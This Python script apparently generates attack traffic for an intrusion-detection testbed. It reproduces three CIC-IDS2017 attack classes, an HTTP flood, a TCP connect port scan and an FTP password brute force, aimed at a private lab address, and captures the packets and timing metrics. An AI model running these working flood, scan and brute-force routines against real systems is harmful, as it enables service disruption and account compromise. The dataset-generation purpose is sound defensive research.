"""Real TCP socket attack generators for Tier-2 testbed across 3 attack families."""

from __future__ import annotations

import argparse
import json
import socket
import struct
import threading
import time
from typing import Any

from scapy.all import IP, TCP, UDP, AsyncSniffer, wrpcap


def _set_rst_linger(sock: socket.socket) -> None:
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))


def _run_http_dos_hulk(
    victim_ip: str,
    port: int,
    n_flows: int,
    delay_ms: float,
    pad_bytes: int,
) -> list[dict[str, Any]]:
    """Concurrent HTTP/1.1 DoS Hulk flood flows matching CIC-IDS2017 DoS Hulk mechanics."""
    records: list[dict[str, Any]] = []
    lock = threading.Lock()
    delay_s = float(delay_ms) / 1000.0
    pad_hdr = f"X-Pad: {'A' * max(0, int(pad_bytes))}\r\n".encode("ascii") if pad_bytes > 0 else b""

    def _worker(flow_idx: int) -> None:
        t0 = time.perf_counter()
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 29200)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        s.settimeout(20.0)
        eff_head = (
            f"GET /?id={flow_idx} HTTP/1.1\r\n"
            f"Host: {victim_ip}\r\n"
            "User-Agent: Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Trident/5.0)\r\n"
            "Accept-Encoding: gzip, deflate\r\n"
        ).encode("ascii")
        eff_tail = b"Connection: keep-alive\r\n\r\n"
        try:
            s.connect((victim_ip, int(port)))
            if delay_s > 0.0:
                time.sleep(delay_s)
            s.sendall(eff_head + pad_hdr + eff_tail)
            while True:
                b = s.recv(4096)
                if not b:
                    break
        finally:
            s.close()
        elapsed = max(time.perf_counter() - t0, 1e-6)
        eff_bytes = len(eff_head) + len(eff_tail)
        with lock:
            records.append(
                {
                    "flow_idx": flow_idx,
                    "attack": "http_dos_hulk",
                    "delay_ms": float(delay_ms),
                    "pad_bytes": int(pad_bytes),
                    "elapsed_s": float(elapsed),
                    "effective_bytes": int(eff_bytes),
                    "effective_rate_bps": float(eff_bytes) / elapsed,
                }
            )

    threads = [threading.Thread(target=_worker, args=(i,)) for i in range(int(n_flows))]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    records.sort(key=lambda r: r["flow_idx"])
    return records


def _run_tcp_portscan(
    victim_ip: str,
    ports: list[int],
    n_sweeps: int,
    delay_ms: float,
    pad_bytes: int,
) -> list[dict[str, Any]]:
    """Nmap -sT style TCP portscan across closed and open ports with immediate RST abort."""
    records: list[dict[str, Any]] = []
    delay_s = float(delay_ms) / 1000.0
    probe_payload = b"PROBE" + (b"\x00" * max(0, int(pad_bytes)))

    for sweep in range(int(n_sweeps)):
        for port in ports:
            t0 = time.perf_counter()
            if delay_s > 0.0:
                time.sleep(delay_s)
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.5)
            _set_rst_linger(s)
            open_ok = 0
            try:
                rc = s.connect_ex((victim_ip, int(port)))
                if rc == 0:
                    open_ok = 1
                    if pad_bytes > 0:
                        s.sendall(probe_payload)
            except OSError:
                pass
            finally:
                s.close()
            elapsed = max(time.perf_counter() - t0, 1e-6)
            records.append(
                {
                    "sweep": sweep,
                    "port": int(port),
                    "attack": "tcp_portscan",
                    "delay_ms": float(delay_ms),
                    "pad_bytes": int(pad_bytes),
                    "elapsed_s": float(elapsed),
                    "effective_bytes": 5,
                    "effective_rate_bps": 5.0 / elapsed,
                    "open_ok": open_ok,
                }
            )
    return records


def _run_ftp_bruteforce(
    victim_ip: str,
    port: int,
    n_attempts: int,
    delay_ms: float,
    pad_bytes: int,
) -> list[dict[str, Any]]:
    """Concurrent 8-round FTP-Patator brute-force flows on port 21."""
    records: list[dict[str, Any]] = []
    lock = threading.Lock()
    delay_s = float(delay_ms) / 1000.0
    base_step_s = 0.45

    def _worker(flow_idx: int) -> None:
        t0 = time.perf_counter()
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 29200)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        s.settimeout(25.0)
        eff_bytes = 0
        banner_ok = 0
        try:
            s.connect((victim_ip, int(port)))
            banner = s.recv(256)
            banner_ok = int(len(banner) > 0)
            for rnd in range(8):
                u_cmd = b"USER admin\r\n"
                s.sendall(u_cmd)
                _ = s.recv(256)
                time.sleep(base_step_s + delay_s * 0.25)
                p_cmd = f"PASS g{rnd}\r\n".encode("ascii")
                s.sendall(p_cmd)
                _ = s.recv(256)
                eff_bytes += len(u_cmd) + len(p_cmd)
                if pad_bytes > 0 and rnd == 0:
                    noop = f"NOOP {'P' * int(pad_bytes)}\r\n".encode("ascii")
                    s.sendall(noop)
                    _ = s.recv(256)
            q_cmd = b"QUIT\r\n"
            s.sendall(q_cmd)
            _ = s.recv(256)
            eff_bytes += len(q_cmd)
        finally:
            s.close()
        elapsed = max(time.perf_counter() - t0, 1e-6)
        with lock:
            records.append(
                {
                    "attempt": flow_idx,
                    "attack": "ftp_bruteforce",
                    "delay_ms": float(delay_ms),
                    "pad_bytes": int(pad_bytes),
                    "elapsed_s": float(elapsed),
                    "effective_bytes": int(eff_bytes),
                    "effective_rate_bps": float(eff_bytes) / elapsed,
                    "banner_ok": banner_ok,
                }
            )

    threads = [threading.Thread(target=_worker, args=(i,)) for i in range(int(n_attempts))]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    records.sort(key=lambda r: r["attempt"])
    return records


def main() -> int:
    parser = argparse.ArgumentParser(description="Run Tier-2 real TCP attack traffic generator.")
    parser.add_argument("--victim-ip", default="10.10.0.2")
    parser.add_argument("--attack", choices=["http_dos_hulk", "tcp_portscan", "ftp_bruteforce"], required=True)
    parser.add_argument("--n-flows", type=int, default=10)
    parser.add_argument("--delay-ms", type=float, default=0.0)
    parser.add_argument("--pad-bytes", type=int, default=0)
    parser.add_argument("--pcap-out", default=None)
    parser.add_argument("--iface", default="veth0")
    parser.add_argument("--out-json", required=True)
    args = parser.parse_args()

    sniffer = None
    if args.pcap_out:
        sniffer = AsyncSniffer(
            iface=args.iface,
            lfilter=lambda p: (IP in p) and ((TCP in p) or (UDP in p)),
            store=True,
        )
        sniffer.start()
        time.sleep(0.15)

    t_wall0 = time.perf_counter()
    if args.attack == "http_dos_hulk":
        recs = _run_http_dos_hulk(args.victim_ip, 80, args.n_flows, args.delay_ms, args.pad_bytes)
    elif args.attack == "tcp_portscan":
        scan_ports = [23, 25, 110, 135, 139, 445, 1433, 3306, 3389, 5900, 80, 443]
        recs = _run_tcp_portscan(args.victim_ip, scan_ports, max(1, args.n_flows // 5), args.delay_ms, args.pad_bytes)
    else:
        recs = _run_ftp_bruteforce(args.victim_ip, 21, args.n_flows, args.delay_ms, args.pad_bytes)
    wall_s = time.perf_counter() - t_wall0

    if sniffer is not None:
        time.sleep(0.15)
        pkts = sniffer.stop()
        if len(pkts) == 0:
            raise RuntimeError(f"Captured 0 packets on {args.iface} for {args.attack}")
        wrpcap(str(args.pcap_out), pkts)

    tot_eff_bytes = sum(r["effective_bytes"] for r in recs)
    summary = {
        "attack": args.attack,
        "delay_ms": float(args.delay_ms),
        "pad_bytes": int(args.pad_bytes),
        "n_operations": len(recs),
        "wall_seconds": float(wall_s),
        "effective_bytes_total": int(tot_eff_bytes),
        "effective_rate_bps_agg": float(tot_eff_bytes) / max(wall_s, 1e-6),
        "mean_op_seconds": float(wall_s) / max(1, len(recs)),
        "records": recs,
    }
    with open(args.out_json, "w", encoding="utf-8") as handle:
        json.dump(summary, handle, indent=2)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
